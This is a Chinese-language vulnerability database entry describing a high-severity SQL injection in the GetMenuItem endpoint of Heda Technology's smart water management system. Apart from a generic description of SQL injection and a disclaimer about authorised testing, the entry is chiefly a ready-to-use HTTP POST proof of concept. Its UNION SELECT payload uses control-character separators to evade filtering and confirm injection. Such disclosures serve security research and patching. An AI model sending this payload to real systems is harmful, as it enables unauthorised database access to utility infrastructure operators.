---
title: 和达科技智慧水务综合管理系统 GetMenuItem SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 和达科技智慧水务综合管理系统
published: '2025-01-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1ed33fd0-10b2-41eb-85ad-520ce95bff17
biupoc_url: https://poc.biu.life/ti/N7-VkRtCMjJRIPc1E56cOcrMA-RB7Rko9AORDPTEODJiLh3mnHadB5fd3-Ej76YkNNyd8fsTmfEKThLD_mcEcPQnjqUEgTNbOgMQT3qdg1Fp6lB7yHG6tVrtDeBuL3pT6w
references:
- https://www.ddpoc.com/DVB-2023-5093.html
- https://www.ddpoc.com/DVB-2023-5091.html
- https://github.com/zan8in/wy876-POC
- https://www.hddznet.com/
- https://cn-sec.com/archives/3955585.html
- http://jsnews.jschina.com.cn/shms/201808/t20180830_1875997.shtml
---

# 和达科技智慧水务综合管理系统 GetMenuItem SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N7-VkRtCMjJRIPc1E56cOcrMA-RB7Rko9AORDPTEODJiLh3mnHadB5fd3-Ej76YkNNyd8fsTmfEKThLD_mcEcPQnjqUEgTNbOgMQT3qdg1Fp6lB7yHG6tVrtDeBuL3pT6w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：和达科技智慧水务综合管理系统
- **收录日期**：2025-01-16
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /DataSrvs/UCCGSrv.asmx/GetMenuItem HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 110
Content-Type: application/x-www-form-urlencoded
Cookie: 
Accept-Encoding: gzip

name=%27)%1eunion%1eselect null,sys.fn_sqlvarbasetostr(HashBytes('MD5','krgdclmc')),null,null,null,null,null--
```

独立文件：[`pocs/2025/2025_和达科技智慧水务综合管理系统-getmenuitem-sql注入漏洞.http`](../../pocs/2025/2025_和达科技智慧水务综合管理系统-getmenuitem-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1ed33fd0-10b2-41eb-85ad-520ce95bff17
- https://www.ddpoc.com/DVB-2023-5093.html
- https://www.ddpoc.com/DVB-2023-5091.html
- https://github.com/zan8in/wy876-POC
- https://www.hddznet.com/
- https://cn-sec.com/archives/3955585.html
- http://jsnews.jschina.com.cn/shms/201808/t20180830_1875997.shtml
